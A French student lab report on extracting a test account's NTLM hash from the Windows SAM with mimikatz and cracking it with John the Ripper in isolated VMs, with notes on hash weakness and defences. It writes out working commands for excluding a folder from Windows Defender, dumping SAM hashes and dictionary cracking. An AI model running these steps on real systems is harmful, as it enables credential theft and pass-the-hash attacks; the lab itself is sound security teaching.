# SP 10 — Extraire et casser un hash NTLM

**Bloc :** 2 — Méthodes anti-forensiques
**Environnement :** VM Windows 10 Pro 22H2 x64 et VM Kali Linux (VMware)
**Outils :** mimikatz 2.2.0, John the Ripper, PowerShell 5.1, dossier partagé VMware
**Date :** 7 décembre 2026

[← Retour au dépôt](../../README.md)

---

## 1. Objectif

Comprendre comment Windows stocke les mots de passe, extraire le hash NTLM d'un compte avec mimikatz, puis le casser avec John the Ripper par une attaque par dictionnaire.

## 2. Notions

- **Windows ne stocke pas les mots de passe en clair.** Il en garde une empreinte (hash) dans la base **SAM** (`C:\Windows\System32\config\SAM`), chiffrée par une clé appelée **SysKey**.
- **LM :** ancien format, très faible (mot de passe coupé en blocs de 7 caractères, mis en majuscules, chiffré en DES). Désactivé depuis Windows Vista.
- **NT / NTLM :** format actuel. C'est un hash **MD4** du mot de passe, **sans sel**. Sans sel signifie que le même mot de passe produit toujours le même hash : deux comptes avec le même mot de passe ont une empreinte identique. Cela rend les attaques par dictionnaire et par rainbow tables très efficaces.
- **Kerberos :** les versions récentes de Windows stockent aussi des clés Kerberos (AES), elles **salées** (le sel intègre le nom du compte). Elles résistent bien mieux que NTLM.
- **Intérêt en investigation :** casser un hash permet d'accéder à un système, de repérer les mots de passe faibles ou réutilisés, et de comprendre une attaque de type *pass-the-hash* (s'authentifier avec le hash sans connaître le mot de passe).

## 3. Préparation du compte de test

Création d'un utilisateur **Francine** avec le mot de passe `esigelec`, puis une connexion unique sous son nom (demandée par le TP) :

```powershell
$p = ConvertTo-SecureString "esigelec" -AsPlainText -Force
New-LocalUser -Name "Francine" -Password $p -FullName "Francine" -Description "Compte TP SP10"
Add-LocalGroupMember -Group "Users" -Member "Francine"
```

## 4. Extraction du hash avec mimikatz

mimikatz est classé **hacktool** : Windows Defender le supprime au téléchargement. Dans cette VM de test isolée, on ajoute une exclusion sur le dossier, puis on récupère les binaires compilés (le dépôt n'a pas `git`, donc téléchargement du zip) :

```powershell
Add-MpPreference -ExclusionPath "C:\Users\analyste\Documents\SP10"
Invoke-WebRequest "https://github.com/ParrotSec/mimikatz/archive/refs/heads/master.zip" -OutFile SP10\mimikatz.zip
Expand-Archive SP10\mimikatz.zip -DestinationPath SP10 -Force
cd C:\Users\analyste\Documents\SP10\mimikatz-master\x64
.\mimikatz.exe
```

Dans mimikatz :
```
privilege::debug      # obtient le privilège de débogage -> Privilege '20' OK
token::elevate        # prend l'identité de NT AUTHORITY\SYSTEM
lsadump::sam          # lit la base SAM et affiche les hash NTLM
```

![Début de lsadump::sam](images/01-mimikatz-lsadump-debut.png)
![Comptes et hash NTLM](images/02-mimikatz-comptes.png)
![Hash NTLM de Francine](images/03-hash-francine.png)

| Compte | RID | Hash NTLM |
|---|---|---|
| Francine | 1002 | `dfc074ecde25f388f5a8de2c2e374eba` |

Observations :
- **Aucune ligne LM**, seulement NTLM : confirmation que Windows n'utilise plus LM.
- Chaque compte possède en plus des clés **Kerberos** (aes256, aes128) avec un *Default Salt* contenant le nom du compte : ces empreintes-là sont salées, donc bien plus résistantes qu'NTLM.
- `privilege::debug` puis `token::elevate` sont nécessaires : lire la SAM exige les droits SYSTEM, qu'un simple administrateur n'a pas directement.

## 5. Transfert vers Kali

Le hash est mis au format `utilisateur:hash` attendu par John, puis transféré par le dossier partagé (comme en [SP 7](../../bloc1-acquisition/sp07-montage-linux/README.md)) :

```powershell
Set-Content hash_francine.txt "Francine:dfc074ecde25f388f5a8de2c2e374eba"
Copy-Item hash_francine.txt "\\vmware-host\Shared Folders\partage\"
```
```bash
# Kali
cp /mnt/hgfs/partage/hash_francine.txt ~/sp10/
```

## 6. Cassage avec John the Ripper

Le TP fournit une wordlist `passlist_homemade.txt` non disponible ici. Elle a été remplacée par une petite liste contenant `esigelec` parmi des mots courants, pour reproduire l'attaque par dictionnaire :

```bash
printf '%s\n' azerty 123456 password admin bonjour esigelec motdepasse qwerty soleil cotonou > passlist.txt
john --format=NT --wordlist=passlist.txt hash_francine.txt
john --format=NT --show hash_francine.txt
```

![John casse le hash](images/04-john-crack.png)

**Résultat : `Francine:esigelec`, trouvé en moins d'une seconde.**

- `Loaded 1 password hash (NT [MD4 256/256 AVX2])` : John confirme qu'NTLM est un simple MD4 et exploite les instructions AVX2 du processeur, d'où une vitesse énorme.
- Le mot de passe étant dans la liste, il est trouvé au premier passage utile.

## 7. Analyse

- **NTLM est intrinsèquement faible.** MD4 est rapide à calculer et sans sel : une machine teste des milliards de candidats par seconde, et deux mots de passe identiques donnent le même hash. C'est l'opposé des fonctions modernes (bcrypt, Argon2), volontairement lentes et salées.
- **La force du mot de passe est le vrai rempart.** `esigelec`, mot court et prévisible, tombe instantanément. Un mot de passe long et aléatoire résisterait, non parce qu'NTLM serait meilleur, mais parce que l'espace à parcourir deviendrait trop grand.
- **L'extraction demande un accès privilégié.** Il faut déjà être administrateur sur la machine (ou lire une sauvegarde de la SAM). Le danger vient surtout de l'étape *d'après* : avec les hash, l'attaquant teste la réutilisation des mots de passe sur d'autres comptes et systèmes.
- **Côté défense :** mots de passe longs, uniques, MFA, et surveillance des outils comme mimikatz (que Defender détecte, ce qui est en soi un signal d'alerte).

## 8. Limites

- L'attaque par dictionnaire ne trouve qu'un mot de passe **présent dans la liste**. Un mot de passe absent demanderait une attaque par force brute ou par règles, bien plus longue.
- `lsadump::sam` lit la SAM locale ; sur un domaine, les hash sont dans la base Active Directory (`NTDS.dit`), avec d'autres méthodes d'extraction.
- La wordlist du TP n'étant pas disponible, une liste équivalente a été recréée.

## 9. Problèmes rencontrés

| Problème | Solution |
|---|---|
| `Add-LocalGroupMember -Group "Utilisateurs"` échoue | Windows en anglais : le groupe s'appelle `Users` |
| `git` introuvable sur la VM Windows | Téléchargement du dépôt en zip avec `Invoke-WebRequest` |
| Windows Defender supprime mimikatz | Exclusion du dossier avec `Add-MpPreference` avant extraction |

## 10. Conclusion

Le hash NTLM du compte Francine a été extrait de la base SAM avec mimikatz, transféré sur Kali, puis cassé par John the Ripper en moins d'une seconde grâce à une attaque par dictionnaire. NTLM, simple hash MD4 sans sel, n'offre aucune protection contre un mot de passe faible : seul un mot de passe long et unique ralentit réellement l'attaque. Cette séquence illustre à la fois une technique d'investigation (récupérer des identifiants d'un système) et la raison d'être des politiques de mots de passe robustes.
